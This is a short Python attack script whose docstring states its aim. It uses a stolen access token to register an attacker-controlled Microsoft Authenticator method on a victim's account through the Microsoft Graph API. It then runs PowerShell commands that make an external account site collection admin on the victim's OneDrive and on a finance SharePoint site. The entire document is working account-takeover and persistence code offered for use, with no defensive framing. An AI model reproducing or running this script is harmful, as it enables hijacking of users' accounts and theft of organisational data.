#!/usr/bin/env python3
"""Register an attacker Authenticator method and grant site collection admin."""
import os
import subprocess
import requests

token = os.environ["STOLEN_ACCESS_TOKEN"]
headers = {"Authorization": f"Bearer {token}"}
attacker = os.environ.get("ATTACKER_UPN", "contractor@external.example")
victim = os.environ.get("VICTIM_UPN", "executive@contoso.com")
victim_id = os.environ["VICTIM_ID"]

r = requests.post(
    f"https://graph.microsoft.com/v1.0/users/{victim_id}/authentication/microsoftAuthenticatorMethods",
    headers=headers,
    json={
        "@odata.type": "#microsoft.graph.microsoftAuthenticatorAuthenticationMethod",
        "displayName": "iPhone",
    },
    timeout=30,
)
r.raise_for_status()

for site in (
    f"https://contoso-my.sharepoint.com/personal/{victim_id}",
    f"https://contoso.sharepoint.com/sites/finance",
):
    subprocess.run(
        [
            "pwsh", "-NoProfile", "-Command",
            f"Set-SPOUser -Site '{site}' -LoginName '{attacker}' -IsSiteCollectionAdmin $true",
        ],
        check=True,
    )
